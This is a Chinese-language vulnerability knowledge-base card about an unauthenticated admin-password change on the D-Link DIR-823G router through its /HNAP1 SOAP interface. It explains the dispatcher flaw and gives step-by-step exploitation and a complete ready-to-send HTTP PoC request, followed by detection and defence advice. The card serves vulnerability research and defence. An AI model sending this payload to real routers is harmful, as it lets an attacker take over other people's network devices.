---
id: iot-dlink-dir823g-hnap1-setpasswdsettings-unauth-password-change
title: D-Link DIR-823G /HNAP1 SOAP 接口缺鉴权：未认证调用 SetPasswdSettings 直接改管理员密码
type: scenario
domain: iot
path: iot
technique: dlink-dir823g-hnap1-setpasswdsettings-unauth-password-change
tags:
- iot
- router
- dlink
- hnap
- goahead
- soap
- unauthenticated
- password-change
- auth-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1423
  verified_at: '2026-12-20T12:38:52+08:00'
  notes: 已对照原文与 img12-15、18 核对：img13 /HNAP1 Login SOAP 报文（HNAP_AUTH、uid/PrivateKey Cookie）、img14 handle_HNAP1（img12 注册，原文称位于 0x42383C）从 wp+0x524 取函数名查 0x058C560 函数表、img15 函数表结构（名称指针+函数指针）、原文 SetPasswdSettings PoC 不含 Cookie/HNAP_AUTH 且 NewPassword hackedbyhac425 + ChangePassword true、管理员密码被改，均与卡一致；RunReboot 未授权在原文中明确标注 ddos，卡内仅在变体注明不展开，符合 DoS 排除规则。未验证点：未对设备实跑 PoC；原文未给受影响版本区间，未设 affected_versions。
url: /docs/iot/iot-dlink-dir823g-hnap1-setpasswdsettings-unauth-password-change/
draft: false
kb_aliases:
- SetPasswdSettings 未授权
- HNAP1 改管理员密码
- HNAP SOAP RPC 无鉴权
- DIR-823G 密码修改
- ChangePassword true
- hnap 未授权接口
---

## 一句话结论

D-Link DIR-823G 的 `/HNAP1` 用 SOAP 实现了 RPC：处理器只按 `SOAPAction` 在全局函数表里找到对应函数就调用，部分敏感动作没有登录/鉴权校验；不带任何 Cookie/HNAP_AUTH 直接 POST `SOAPAction: "http://purenetworks.com/HNAP1/SetPasswdSettings"` 的 SOAP 报文把 `<ChangePassword>true</ChangePassword>` 与 `<NewPassword>` 设为攻击者口令，即可把管理员密码改成 `hackedbyhac425`。

## 原理

- **HNAP1 分发机制**：`/HNAP1` 注册到 goahead 的 `handle_HNAP1`（`sub_42383C`）；它从 `wp` 结构体（`wp+0x524`）取出本次请求要调用的 HNAP 函数名，再去全局函数表 `0x058C560`（每项 4 字节函数名指针 + 4 字节函数地址，如 Login、SetMultipleActions、GetDeviceSettings、SetPasswdSettings 等）里遍历匹配，找到后调用对应处理函数。
- **鉴权缺口**：正常的 HNAP 登录流会用到 `HNAP_AUTH` 头（HMAC+时间戳）与 `PrivateKey`/`uid` Cookie 等凭据，但分发器本身并不对每个动作强制校验会话——`SetPasswdSettings` 等函数被直接调用也能生效（文章称"有的接口没有权限校验"）。
- **改密报文**：SOAP Body 里的 `<SetPasswdSettings><NewPassword>hackedbyhac425</NewPassword><ChangePassword>true</ChangePassword></SetPasswdSettings>` 被处理函数写入管理员口令，`ChangePassword=true` 表示执行修改。
- 改密后攻击者可用新密码走正常登录流程进入管理后台，从而接管路由器（进一步可结合固件上传、命令注入等）。

## 触发条件

- 目标为 D-Link DIR-823G（本文在固件 DIR823GA1_FW102B03 上验证），`/HNAP1` 可达（LAN 侧默认，或 WAN 侧管理未关闭）。
- 该动作未要求有效 HNAP 会话（原样固件默认满足）。

## 利用步骤

1. 抓包了解 `/HNAP1` 报文格式：`POST /HNAP1/`，`Content-Type: text/xml; charset=UTF-8`，`SOAPAction: "http://purenetworks.com/HNAP1/<函数名>"`，Body 为 SOAP Envelope。
2. 构造 `SOAPAction: "http://purenetworks.com/HNAP1/SetPasswdSettings"` 的请求，Body 填 `NewPassword` 与 `ChangePassword=true`，不带 Cookie/HNAP_AUTH 直接发送。
3. 管理员密码即被改为设定值（本文 `hackedbyhac425`）。
4. 用新密码正常登录管理后台，完成接管。

## PoC

```http
POST /HNAP1/ HTTP/1.1
Host: 192.168.0.1
Content-Length: 402
User-Agent: Mozilla/5.0
Content-Type: text/xml; charset=UTF-8
X-Requested-With: XMLHttpRequest
SOAPAction: "http://purenetworks.com/HNAP1/SetPasswdSettings"
Connection: close

<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><SetPasswdSettings xmlns="http://purenetworks.com/HNAP1/"><NewPassword>hackedbyhac425</NewPassword><ChangePassword>true</ChangePassword></SetPasswdSettings></soap:Body></soap:Envelope>
```

发送后管理员密码变为 `hackedbyhac425`。

## 变体与关联

- 变体：同一分发器下其他 HNAP 动作（如 `RunReboot`）也未授权（属仅重启的 DoS，不在此卡展开）；`SOAPAction` 可用完整 URL 形式 `http://purenetworks.com/HNAP1/SetPasswdSettings`。
- 关联：[[iot-dlink-dir823g-cve-2019-7298-hnap1-echo-system-command-injection]]（同一 `/HNAP1` 处理器把 POST 报文拼进 `echo` 日志命令的未授权命令注入）；[[iot-dlink-dir823g-cve-2019-7297-hnap-getnetworktomographyresult-address-ping-command-injection]]（同固件 HNAP 动作的 ping 命令注入）；[[iot-dlink-dir823g-cgibin-unauth-settings-syslog-firmware]]（同固件 cgi-bin 未授权敏感接口）。
- 边界：固件修复（对敏感 HNAP 动作加鉴权）、仅 LAN 可达时需先位于内网；若路由器已修改默认配置使 HNAP 关闭则失效。

## 检测与防御

- 防御：在 HNAP 分发器对除 Login 等登录前白名单外的所有动作强制校验会话（HNAP_AUTH/PrivateKey）；固件升级；关闭 WAN 侧管理，管理界面仅限可信 LAN。
- 检测：无 Cookie/HNAP_AUTH 却带 `SOAPAction` 指向 SetPasswdSettings/RunReboot 等敏感动作的 POST；管理员口令被修改后原会话失效、重新登录的日志；`/HNAP1` 异常来源 IP。
- 响应：恢复管理员口令为强口令、检查是否被刷入改版固件或添加了持久化配置，升级固件。
